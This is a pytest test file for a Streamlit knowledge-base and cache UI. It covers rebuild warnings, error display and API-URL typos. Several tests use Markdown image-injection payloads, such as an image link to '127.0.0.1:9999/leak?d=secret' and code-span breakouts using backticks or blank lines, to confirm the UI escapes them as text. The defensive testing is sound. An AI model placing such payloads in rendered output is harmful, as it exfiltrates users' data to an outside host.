    """Stub the /kb endpoints with an index that keeps rebuilding, and a clock that is past
    the UI's wait for the rebuild once it has asked for the status."""
    clock = [0.0]
    status = {"state": "rebuilding", "error": None, "built_at": None, "seconds": None, "kb_version": "v2",
              "index_version": "v1", "chunks": 3, "up_to_date": False}

    def api(method, url, **kwargs):
        if url.endswith("/kb/status"):
            clock[0] += 1000
            return reply(status)
        if method == "GET" and url.endswith("/kb/pages"):
            return reply({"pages": [{"name": "notes.md", "source": "user", "chars": 7}], "status": status})
        if method == "POST" and url.endswith("/kb/pages"):
            return reply({"name": "notes.md", "replaced": False, "status": "rebuilding"})
        if method == "POST" and url.endswith("/kb/rebuild"):
            return reply({"status": "rebuilding"})
        if method == "DELETE" and url.endswith("/kb/pages/notes.md"):
            return reply({"name": "notes.md", "status": "rebuilding"})
        return no_api()

    sleep = time.sleep
    monkeypatch.setattr(requests, "request", api)
    monkeypatch.setattr(time, "monotonic", lambda: clock[0])
    monkeypatch.setattr(time, "sleep", lambda seconds: sleep(min(seconds, 0.01)))


def add_page(at):
    [name] = [t for t in at.text_input if t.label == "Page name"]
    name.input("notes.md")
    [text] = [t for t in at.text_area if t.label.startswith("Or paste the content")]
    text.input("# Notes")
    [add] = [b for b in at.button if b.label == "Add page"]
    add.click().run()


def press(label):
    def action(at):
        at.run()  # the buttons are there once the pages are listed
        [button] = [b for b in at.button if b.label == label]
        button.click().run()
    return action


# Each of these draws the page again once the wait is over, and the warning has to be there then
@pytest.mark.parametrize("action, messages", [
    (add_page, ["Added notes.md."]),
    (press("Rebuild index"), []),
    (press("Delete"), ["Removed notes.md."]),
], ids=["add-a-page", "rebuild", "delete"])
def test_a_rebuild_that_takes_too_long_is_still_reported_after_the_page_is_drawn_again(
        app, monkeypatch, action, messages):
    stay_rebuilding(monkeypatch)
    action(app)

    still = "Still rebuilding, press Refresh in a moment."
    assert [as_text(s.value) for s in app.success] == messages
    assert still in [w.value for w in app.warning]
    assert not app.exception

    app.run()  # shown once, like the message
    assert not app.success
    assert still not in [w.value for w in app.warning]


def locked():
    resp = reply({"detail": "the index is locked"})
    resp.status_code = 500
    return resp


# An error from /kb/status during the wait has to be there once the page is drawn again, too
@pytest.mark.parametrize("action, messages", [
    (add_page, ["Added notes.md."]),
    (press("Rebuild index"), []),
    (press("Delete"), ["Removed notes.md."]),
], ids=["add-a-page", "rebuild", "delete"])
@pytest.mark.parametrize("failure, errors, code", [
    (locked, ["HTTP 500"], ["the index is locked"]),
    (no_api, ["Could not reach the API: no API in these tests"], []),
], ids=["http-500", "api-down"])
def test_an_error_while_waiting_for_a_rebuild_is_shown_after_the_page_is_drawn_again(
        app, monkeypatch, action, messages, failure, errors, code):
    status = {"state": "ready", "error": None, "built_at": None, "seconds": None, "kb_version": "v2",
              "index_version": "v2", "chunks": 3, "up_to_date": True}

    def api(method, url, **kwargs):
        if url.endswith("/kb/status"):
            return failure()
        if method == "GET" and url.endswith("/kb/pages"):
            return reply({"pages": [{"name": "notes.md", "source": "user", "chars": 7}], "status": status})
        if method == "POST" and url.endswith("/kb/pages"):
            return reply({"name": "notes.md", "replaced": False, "status": "rebuilding"})
        if method == "POST" and url.endswith("/kb/rebuild"):
            return reply({"status": "rebuilding"})
        if method == "DELETE" and url.endswith("/kb/pages/notes.md"):
            return reply({"name": "notes.md", "status": "rebuilding"})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    action(app)

    assert [as_text(s.value) for s in app.success] == messages
    assert [as_text(e.value) for e in app.error] == errors
    assert [c.value for c in app.code] == code
    assert not app.exception

    app.run()  # shown once, like the message
    assert not app.success
    assert not app.error
    assert not app.code


# While the index is rebuilding the tab says so, and doesn't also say to rebuild it
@pytest.mark.parametrize("action, warnings", [
    (lambda at: at.run(), []),
    (add_page, ["Still rebuilding, press Refresh in a moment."]),
], ids=["page-drawn", "add-a-page"])
def test_the_tab_doesnt_ask_for_a_rebuild_while_one_is_going(app, monkeypatch, action, warnings):
    stay_rebuilding(monkeypatch)
    action(app)

    [kb] = [tab for tab in app.tabs if tab.label == "Knowledge Hub"]
    assert [w.value for w in kb.warning] == warnings
    assert [m.value for m in kb.metric if m.label == "Index"] == ["Rebuilding..."]
    assert not app.exception


# A page put into kb/user_corpus by hand can have an image in its name, and its chunk ids start
# with the name. Markdown shows these as text, with each ASCII punctuation character escaped.
PAGE = "![x](https:127.0.0.1:9999?d=secret).md"
PAGE_AS_TEXT = r"\!\[x\]\(https\:127\.0\.0\.1\:9999\?d\=secret\)\.md"
LEAK_AS_TEXT = r"\!\[x\]\(http\:\/\/127\.0\.0\.1\:9999\/leak\?d\=secret\)"


def markdown_sent(at):
    """Every text the page sends to the browser to show as Markdown, but the labels and help of
    its widgets, which ui.py writes itself."""
    texts = [e.value for kind in (at.markdown, at.caption, at.success, at.info, at.warning, at.error)
             for e in kind]
    texts += [text for m in at.metric for text in (m.label, m.value, m.delta)]
    return texts + [e.label for e in at.expander]


def search(at):
    [question] = [t for t in at.text_input if t.label == "Question"]
    question.input("notes")
    [button] = [b for b in at.button if b.label == "Search"]
    button.click().run()


@pytest.mark.parametrize("action, expected", [
    (lambda at: at.run(), [LEAK_AS_TEXT, f"The last rebuild failed (could not read {PAGE_AS_TEXT}), see logs/app.log."]),
    (press("Delete"), [f"Removed {PAGE_AS_TEXT}."]),
    (add_page, [f"Replaced {PAGE_AS_TEXT}."]),
    (search, [f"{PAGE_AS_TEXT}\\#0 · score 0.900 · added"]),
], ids=["page-drawn", "delete", "add-a-page", "search"])
def test_what_the_api_says_about_pages_is_shown_as_text(app, monkeypatch, action, expected):
    status = {"state": "error", "error": f"could not read {PAGE}", "built_at": None, "seconds": None,
              "kb_version": "v2", "index_version": "v1", "chunks": LEAK, "up_to_date": False}

    def api(method, url, **kwargs):
        if url.endswith("/kb/status"):
            return reply(status)
        if method == "GET" and url.endswith("/kb/pages"):
            return reply({"pages": [{"name": PAGE, "source": "user", "chars": 7}], "status": status})
        if method == "POST" and url.endswith("/kb/pages"):
            return reply({"name": PAGE, "replaced": True, "status": "rebuilding"})
        if method == "DELETE":
            return reply({"name": PAGE, "status": "rebuilding"})
        if url.endswith("/kb/search"):
            return reply({"hits": [{"id": f"{PAGE}#0", "score": 0.9, "page": PAGE, "text": "Notes"}]})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    action(app)

    sent = markdown_sent(app)
    assert set(expected) <= set(sent)
    assert not [text for text in sent if "![" in text], "Markdown would load the image"
    # an option of a select box is shown as plain text
    assert [s.options for s in app.selectbox if s.label == "Remove an added page"] == [[PAGE]]
    assert not app.exception


@pytest.mark.parametrize("request_id, code", [
    (f"r1` {LEAK} `", f"`` r1` {LEAK} ` ``"),  # its backticks would end a code span of one, before the image
    # and so would a blank line, which ends the paragraph, or a line that starts a heading. A \r is a
    # line break too, and a line break in code shows as a space.
    (f"r1\n\n{LEAK}", f"` r1  {LEAK} `"),
    (f"r1\r\n\r\n{LEAK}", f"` r1  {LEAK} `"),
    (f"r1\r\r{LEAK}", f"` r1  {LEAK} `"),
    (f"r1\n# {LEAK}", f"` r1 # {LEAK} `"),
], ids=["backticks", "blank-line", "crlf", "cr", "heading"])
def test_what_the_api_says_about_an_answer_is_shown_as_text(app, monkeypatch, request_id, code):
    get_answer(app, monkeypatch, "Hi", request_id=request_id, cache_status="hit", cache_hit=LEAK)

    [caption] = [c.value for c in app.caption if " · request_id: " in c.value]
    assert caption.endswith(f" · request_id: {code}")
    [info] = [i.value for i in app.info]
    assert info.startswith(f"This answer came from the **{LEAK_AS_TEXT} cache**, not a fresh generation.")
    assert not app.exception


def test_a_pipeline_typed_in_is_shown_as_text(monkeypatch):
    monkeypatch.setitem(sys.modules, "compressor", None)  # the UI runs apart from the API's code
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30).run()
    [pipeline] = [t for t in at.text_input if t.label == "Compression pipeline"]
    pipeline.input(f"x` {LEAK} `")
    get_answer(at, monkeypatch, "Hi")

    [caption] = [c.value for c in at.caption if " · request_id: " in c.value]
    assert f" · pipeline: `` x` {LEAK} ` `` · " in caption
    assert not at.exception


# The key is cut to 12 characters, enough for an image after a backtick that ends the code span, or
# after a blank line, which ends the paragraph and the span with it
@pytest.mark.parametrize("entry, shown", [
    ({"key": "`![](//e.co)" + "0" * 52, "input_tokens_raw": LEAK, "input_tokens_compressed": 10,
      "output_tokens": None},
     ["`` `![](//e.co)… `` · expires in 10.0 min",
      f"input tokens {LEAK_AS_TEXT} raw / 10 compressed · output tokens -"]),
    ({"key": "\n\n![](//e.c)" + "0" * 52, "input_tokens_raw": 10, "input_tokens_compressed": LEAK,
      "output_tokens": LEAK},
     ["`   ![](//e.c)… ` · expires in 10.0 min",
      f"input tokens 10 raw / {LEAK_AS_TEXT} compressed · output tokens {LEAK_AS_TEXT}"]),
], ids=["backtick", "blank-line"])
def test_what_the_api_says_about_a_cached_answer_is_shown_as_text(app, monkeypatch, entry, shown):
    entry = {**entry, "expires_in_seconds": 600, "text": "Cached."}
    monkeypatch.setattr(requests, "get", lambda url, timeout: reply(
        {"enabled": True, "entries": [entry], "max_entries": 100, "ttl_seconds": 3600, "semantic": {}}
    ))
    press("Load / refresh")(app)

    assert set(shown) <= set(markdown_sent(app))
    assert not app.exception


def down(*args, **kwargs):  # an error that repeats what it was given, like a URL the API redirected to
    raise requests.ConnectionError(f"no API at {LEAK}")


def listed(url, timeout):
    entry = {"key": "ab" * 32, "expires_in_seconds": 600, "input_tokens_raw": 10,
             "input_tokens_compressed": 10, "output_tokens": 5, "text": "Cached."}
    return reply({"enabled": True, "entries": [entry], "max_entries": 100, "ttl_seconds": 3600, "semantic": {}})


def send(at):
    [prompt] = [t for t in at.text_area if t.label == "Prompt"]
    prompt.input("Hi")
    [button] = [b for b in at.button if b.label == "Send"]
    button.click().run()


def clear_cache(at):
    press("Load / refresh")(at)
    [box] = [c for c in at.checkbox if c.label == "I want to delete every entry in the exact cache"]
    box.check().run()
    press("Clear all")(at)


@pytest.mark.parametrize("stubs, action, message", [
    ({"post": down}, send, "Could not reach the API"),
    ({"get": down}, press("Load summary"), "Could not reach the API"),
    ({"request": down}, lambda at: at.run(), "Could not reach the API"),
    ({"get": down}, press("Load / refresh"), "Could not load the cache"),
    ({"get": listed, "delete": down}, lambda at: [press(label)(at) for label in ("Load / refresh", "Delete")],
     "Could not delete the entry"),
    ({"get": listed, "delete": down}, clear_cache, "Could not clear the cache"),
], ids=["ask", "telemetry", "knowledge-hub", "load-the-cache", "delete-an-entry", "clear-the-cache"])
def test_errors_are_shown_as_text(app, monkeypatch, stubs, action, message):
    for name, stub in stubs.items():
        monkeypatch.setattr(requests, name, stub)
    action(app)

    sent = markdown_sent(app)
    assert f"{message}: no API at {LEAK_AS_TEXT}" in sent
    assert not [text for text in sent if "![" in text], "Markdown would load the image"
    assert not app.exception


TYPO = "http://127.0.0..1:8000"
TYPO_ERROR = "Failed to parse: '127.0.0..1', label empty or too long"


def typo(*args, **kwargs):  # what requests raises for TYPO: urllib3's error, a ValueError, passed on as it is
    raise LocationParseError("'127.0.0..1', label empty or too long")


@pytest.mark.parametrize("stubs, action, message", [
    ({"post": typo}, send, "Could not reach the API"),
    ({"get": typo}, press("Load summary"), "Could not reach the API"),
    ({"request": typo}, lambda at: at.run(), "Could not reach the API"),
    ({"get": typo}, press("Load / refresh"), "Could not load the cache"),
    ({"get": listed, "delete": typo}, lambda at: [press(label)(at) for label in ("Load / refresh", "Delete")],
     "Could not delete the entry"),
    ({"get": listed, "delete": typo}, clear_cache, "Could not clear the cache"),
], ids=["ask", "telemetry", "knowledge-hub", "load-the-cache", "delete-an-entry", "clear-the-cache"])
def test_a_typo_in_the_api_url_is_shown_as_an_error(app, monkeypatch, stubs, action, message):
    for name, stub in stubs.items():
        monkeypatch.setattr(requests, name, stub)
    action(app)

    assert f"{message}: {TYPO_ERROR}" in [as_text(text) for text in markdown_sent(app)]
    assert not app.exception


def test_a_typo_in_the_api_url_is_refused_before_anything_is_sent(monkeypatch):
    # the real requests, which the Knowledge Hub tab calls on every run: urllib3 refuses the host
    # before it opens a connection
    monkeypatch.setenv("no_proxy", "*")  # straight to the host, whatever HTTP proxy is set
    real_request = requests.request

    def request(method, url, **kwargs):
        if not url.startswith(TYPO):
            raise requests.ConnectionError("no API in these tests")
        return real_request(method, url, **kwargs)

    monkeypatch.setattr(requests, "request", request)
    at = AppTest.from_file(str(UI), default_timeout=30).run()
    [box] = [t for t in at.text_input if t.label == "API base URL"]
    box.input(TYPO).run()

    assert f"Could not reach the API: {TYPO_ERROR}" in [as_text(text) for text in markdown_sent(at)]
    assert not at.exception
